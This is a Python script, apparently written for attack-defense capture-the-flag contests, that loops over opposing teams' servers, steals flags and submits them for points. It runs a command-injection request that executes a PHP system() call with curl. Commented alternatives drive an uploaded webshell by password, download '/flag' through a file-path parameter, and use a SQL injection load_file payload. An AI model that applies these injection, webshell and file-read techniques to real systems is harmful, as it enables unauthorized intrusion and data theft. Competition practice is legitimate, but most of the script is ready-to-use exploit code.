# -*- coding: utf_8 -*-
"""
批量获取并提交flag
"""
tips="""

"""
import requests
import re
import base64

FLAG_FILE="./flag.txt"	#存储flag的本地文本文件

##－－－－－－－－－－－－－－－－以下部分需要根据现场环境修改－－－－－－－－－－－－－－－－－－－－－－－－－－
TEAMS=2			#队伍总数,【需修改】
MY_TEAM=2	#本队序号，从１开始编号，【需修改】
FLAG_POINT=10	#单个flag的分值，【需修改】

PULL_FLAG_URL_BASE="http://4.4.{0}.101"	#所有队伍的web服务器地址，有2个服务器则复制成另一个python脚本，依此类推【需修改】
PUSH_FLAG_URL_BASE="http://192.168.100.1/flag_file.php?token=team{0}&flag=".format(MY_TEAM)	#提交flag的web服务器地址，【需修改】

#GET_SCORE_URL="http://172.17.0.5/score.txt"	#计分牌地址
#GET_RESULT_URL="http://172.17.0.5/result.txt"	#攻击情况地址

CMD_GET_FLAG="""system("curl http://192.168.100.1/Getkey");"""	#用来获取flag需执行的操作系统命令，【需修改】

## ################通过GET方法获取flag，对应后面第67行的s.get
#GET_FLAG_PATH="/sqlgunadmin/downlog.php?downlog=down&filepath=/flag"	#get方式【下载flag】获取flag的path,【需修改】
GET_FLAG_PATH="/sqlgunadmin/downlog.php?downlog=down&cmd="+CMD_GET_FLAG	#get方式【执行命令】获取flag的path,【需修改】
## ################################

## ################通过POST方法获取flag,对应后面第61行的s.post
WEBSHELL_PATH="/sqlgunadmin/kindedit/attached/20190913/20190913130440_63442.php"	#已经上传的webshell的地址，POST方式利用，有个问题：webshell名称不固定！【需修改】
WEBSHELL_PASS="pass"	#上传的webshell的密码,【需修改】
data="{0}={1}".format(WEBSHELL_PASS,CMD_GET_FLAG)
## ################################

FLAG_SUBMMIT_SUCCESS="success"	#flag服务器返回的字符串标志，用来判断flag提交是否成功，【需修改】

headers={"Content-Type": "application/x-www-form-urlencoded"}	#不加这个，可能不能成功，是否还需要其他head参数，需要BP抓包进行确定
##－－－－－－－－－－－－－－－－以上部分需要根据现场环境修改－－－－－－－－－－－－－－－－－－－－－－－－－－

proxies = {
        "http": "http://127.0.0.1:8088",
        "https": "https://127.0.0.1:8088",
    }  # 如果需要指定代理访问进行调试，就加上这个

f=open(FLAG_FILE,"w+")
#p=open("./ttt.txt","r").read()
#p="""{"flag":"%s"}"""
team_list=[i  for i in range(1,TEAMS+1) ]
success_sign=[[i ,0] for i in range(1,TEAMS+1) ]

for i in team_list:
	if i==MY_TEAM:
		continue
	PRE_STR="[ * ] "+str(i)+" -------- "
	s = requests.session()
	#params="""-1%' union select 1,2,load_file('/flag') #-- """
	
	try:
		# #################POST方法获取flag
		#
		#pull_url =(PULL_FLAG_URL_BASE+WEBSHELL_PATH). format(i+1)
		#r = s.post(pull_url,data=data,timeout=2,headers=headers)
		## ################################
		
		## ################GET方法获取flag
		pull_url=PULL_FLAG_URL_BASE.format(i+1)+GET_FLAG_PATH
		r=s.get(pull_url,timeout=2,headers=headers)
		## ################################
		
		flag=r.text
		#此处可能需要正则表达式将flag匹配出来
		#flag=re.findall(r"\s*([a-fA-F\d]{32})\s*", data)[0]
		
		if len(flag)==32:	#假设flag是32位hash值，根据此判断是否获取到了flag
			flag_log=PRE_STR+flag
			print(flag_log)
			f.write(flag_log+"\r\n")
			push_url=PUSH_FLAG_URL_BASE+flag
			print(PRE_STR+push_url)
			
			## ################POST方法提交flag		
			#data="{0}={1}".format(WEBSHELL_PASS,CMD_GET_FLAG)	
			#r=s.post(push_url,data=data,timeout=2,headers=headers)
			## ################################			
			
			## ################GET方法提交flag			
			r=s.get(push_url)
			## ################################
			
			if r.text.find(FLAG_SUBMMIT_SUCCESS)>-1 :
				result=PRE_STR+"Flag push success!"
				success_sign[i-1][1]=1
			else:
				result=PRE_STR+"Flag push fail!"
				success_sign[i-1][1]=0
			print(PRE_STR+r.text)
			print(result)

		else:
			print(PRE_STR+"Flag pull wrong!")
	except Exception as e:
		print(repr(e))
		pass
f.close()
score=0
for c in success_sign:
    print(c)
    score=score+c[1]
print("[ * ] "+"this turn scores : " +str(score*FLAG_POINT))

#print("[ * ] "+"score : " +s.get(GET_SCORE_URL).text)
#print("[ * ] "+"result : \r\n" +s.get(GET_RESULT_URL).text)
